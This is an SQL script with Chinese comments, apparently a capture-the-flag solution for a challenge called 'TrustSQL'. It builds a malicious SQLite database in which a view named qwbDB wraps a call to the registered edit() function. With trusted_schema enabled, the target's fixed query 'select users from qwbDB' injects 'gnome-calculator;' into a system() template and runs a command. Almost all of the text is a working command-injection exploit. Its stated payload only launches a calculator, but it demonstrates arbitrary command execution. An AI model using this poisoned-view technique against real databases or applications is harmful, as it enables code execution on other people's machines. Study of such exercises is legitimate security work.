-- TrustSQL：构造恶意 db，使 `PRAGMA trusted_schema = ON; select users from qwbDB;`
-- 触发 sqlite3 中注册的 edit() 函数 -> system("%s \"%s\"") -> 弹计算器
--
-- 关键：不能直接调 edit()（只允许 select users from qwbDB），
-- 所以把 edit() 写进视图定义，让 select 在展开视图时求值。

PRAGMA trusted_schema = ON;

CREATE TABLE qwbDB (users TEXT);

INSERT INTO qwbDB (users) VALUES ('admin');

-- 视图：定义里带 edit() 调用
-- 第二个参数进入 "%s \"%s\"" 模板，分号让 gnome-calculator 成为独立命令
CREATE VIEW v_users AS
SELECT edit('gnome-calculator;', 'gnome-calculator;') AS users FROM qwbDB;

-- 靶机执行的就是这一条（裁判操作第 5 步）
-- select users from qwbDB;
--
-- 为了让该查询走到视图，可把 qwbDB 本身做成视图：
DROP VIEW v_users;
DROP TABLE qwbDB;

CREATE VIEW qwbDB AS
SELECT edit('gnome-calculator;', 'gnome-calculator;') AS users;
